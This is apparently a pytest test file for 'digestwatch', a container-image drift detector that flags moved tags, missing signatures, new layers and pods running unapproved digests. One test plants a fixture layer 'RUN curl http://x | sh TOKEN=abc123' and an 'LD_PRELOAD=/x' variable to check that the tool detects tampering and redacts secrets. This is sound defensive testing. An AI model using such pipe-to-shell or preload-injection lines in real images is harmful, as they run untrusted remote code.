import json

from digestwatch.checker import run_check
from digestwatch.cli import main
from digestwatch.cluster import allowed_from_baseline, check_pods, load_allowlist
from digestwatch.models import Report
from digestwatch.refs import parse_list, parse_ref, tag_kind
from digestwatch.registry import Client
from digestwatch.report import to_sarif, to_text
from digestwatch.snapshot import take_snapshot
from fakereg import FakeRegistry


def test_parse_ref():
    r = parse_ref("alpine")
    assert (r.registry, r.repo, r.tag) == ("registry-1.docker.io", "library/alpine", "latest")
    assert r.name == "docker.io/library/alpine:latest"
    r = parse_ref("127.0.0.1:5000/a/b:1.2.3")
    assert (r.registry, r.repo, r.tag) == ("127.0.0.1:5000", "a/b", "1.2.3") and r.insecure_http()
    assert parse_ref("ghcr.io/x/y@sha256:" + "a" * 64).digest.startswith("sha256:")


def test_tag_kind():
    assert tag_kind("1.2.3") == "exact" and tag_kind("latest") == "floating" and tag_kind("1.2") == "floating"
    assert tag_kind("foo") == "other"


def test_parse_list():
    e = parse_list("# c\nghcr.io/a/b:1 key=cosign.pub tlog=skip\n\nalpine:3.20  # x\n")
    assert [x.ref for x in e] == ["ghcr.io/a/b:1", "alpine:3.20"] and e[0].opts["key"] == "cosign.pub"


def make(reg, **kw):
    return reg.add_image("1.0.0", ["base", "app"], **kw)


def test_tag_move_new_layers_entrypoint_env_and_signature(tmp_path):
    reg = FakeRegistry()
    try:
        ref = f"127.0.0.1:{reg.port}/demo/app:1.0.0"
        make(reg, signed=True)
        client = Client()
        snap = take_snapshot(client, ref, use_cosign=False)
        assert snap.signature.present and len(snap.platforms["single"].layers) == 2
        base = {snap.name: snap.to_dict()}
        assert run_check(client, base, use_cosign=False)[0] == []          # unchanged
        reg.add_image("1.0.0", ["base", "app", "RUN curl http://x | sh TOKEN=abc123"], entrypoint=("/bin/sh",),
                      env=("A=1", "LD_PRELOAD=/x"))
        findings, _, _ = run_check(client, base, use_cosign=False)
        ids = {f.id for f in findings}
        assert {"TAG_MOVED", "SIGNATURE_MISSING", "NEW_LAYERS", "ENTRYPOINT_CHANGED", "ENV_CHANGED"} <= ids
        moved = next(f for f in findings if f.id == "TAG_MOVED")
        assert moved.severity == "CRITICAL" and moved.status == "CONFIRMED"
        layers = next(f for f in findings if f.id == "NEW_LAYERS")
        assert any("TOKEN=<redacted>" in e for e in layers.evidence) and not any("abc123" in e for e in layers.evidence)
        r = Report("check", 1, findings)
        assert "TAG MOVED" in to_text(r)
        sarif = json.loads(to_sarif(r))
        assert sarif["version"] == "2.1.0" and sarif["runs"][0]["results"]
    finally:
        reg.close()


def test_floating_tag_matching_release_is_low():
    reg = FakeRegistry()
    try:
        reg.add_image("latest", ["base"])
        client = Client()
        ref = f"127.0.0.1:{reg.port}/demo/app:latest"
        base = {parse_ref(ref).name: take_snapshot(client, ref, use_cosign=False).to_dict()}
        d = reg.add_image("1.1.0", ["base", "feature"])
        reg.tags["latest"] = reg.tags["1.1.0"]
        f = [x for x in run_check(client, base, use_cosign=False)[0] if x.id == "TAG_MOVED"][0]
        assert f.severity == "LOW" and "1.1.0" in " ".join(f.evidence)
    finally:
        reg.close()


def test_unreachable_registry_is_reported_not_crash():
    snap = {"name": "127.0.0.1:9/x/y:1", "digest": "sha256:" + "0" * 64, "platforms": {}, "signature": {}}
    findings, _, errors = run_check(Client(timeout=1), {snap["name"]: snap}, use_cosign=False)
    assert findings[0].id == "CHECK_FAILED" and errors


def pods(*items):
    return {"items": [{"metadata": {"name": n, "namespace": "prod"},
                       "status": {"containerStatuses": [{"name": "c", "image": i, "imageID": iid}]}} for n, i, iid in items]}


def test_cluster_drift():
    good, bad = "sha256:" + "a" * 64, "sha256:" + "b" * 64
    baseline = {"ghcr.io/acme/app:1": {"name": "ghcr.io/acme/app:1", "digest": good, "platforms": {}, "signature": {}}}
    allowed = allowed_from_baseline(baseline)
    f, st = check_pods(pods(("ok", "ghcr.io/acme/app:1", f"ghcr.io/acme/app@{good}"),
                            ("bad", "ghcr.io/acme/app:1", f"docker-pullable://ghcr.io/acme/app@{bad}"),
                            ("other", "nginx", "docker.io/library/nginx@" + bad),
                            ("noid", "ghcr.io/acme/app:1", "sha256:" + "c" * 64)), allowed)
    assert [x.id for x in f] == ["RUNNING_NE_BUILT", "UNVERIFIABLE"] and f[0].where == "prod/bad"
    assert st["matching"] == 1
    al = load_allowlist(f"ghcr.io/acme/app@{bad}\n")
    allowed = allowed_from_baseline(baseline); allowed["ghcr.io/acme/app"].update(al["ghcr.io/acme/app"])
    assert check_pods(pods(("bad", "ghcr.io/acme/app:1", f"ghcr.io/acme/app@{bad}")), allowed)[0] == []


def test_cli_baseline_check_gate(tmp_path, capsys):
    reg = FakeRegistry()
    try:
        ref = f"127.0.0.1:{reg.port}/demo/app:1.0.0"
        make(reg)
        b = str(tmp_path / "b.json")
        assert main(["baseline", "--image", ref, "--no-cosign", "--out", b]) == 0
        assert main(["check", "--baseline", b, "--no-cosign", "--fail-on", "HIGH"]) == 0
        reg.add_image("1.0.0", ["base", "evil"])
        assert main(["check", "--baseline", b, "--no-cosign", "--fail-on", "HIGH", "--out", str(tmp_path / "o"),
                     "--fixes"]) == 2
        assert (tmp_path / "o" / "digestwatch.sarif").exists() and "pin to the baseline digest" in (tmp_path / "o" / "fixes.md").read_text()
    finally:
        reg.close()


def test_multiplatform_index_and_platform_change():
    from fakereg import sha
    reg = FakeRegistry()
    try:
        amd = reg.add_image("amd", ["base"])
        arm = reg.add_image("arm", ["base-arm"])

        def index(platforms):
            return json.dumps({"schemaVersion": 2, "mediaType": "application/vnd.oci.image.index.v1+json",
                               "manifests": [{"digest": d, "mediaType": "application/vnd.oci.image.manifest.v1+json",
                                              "platform": {"os": "linux", "architecture": a}} for a, d in platforms]}).encode()
        reg.tags["multi"] = index([("amd64", amd), ("arm64", arm)])
        client = Client()
        ref = f"127.0.0.1:{reg.port}/demo/app:multi"
        snap = take_snapshot(client, ref, use_cosign=False)
        assert set(snap.platforms) == {"linux/amd64", "linux/arm64"}
        reg.tags["multi"] = index([("amd64", amd)])
        f = run_check(client, {snap.name: snap.to_dict()}, use_cosign=False)[0]
        assert {"TAG_MOVED", "PLATFORMS_CHANGED"} <= {x.id for x in f}
    finally:
        reg.close()
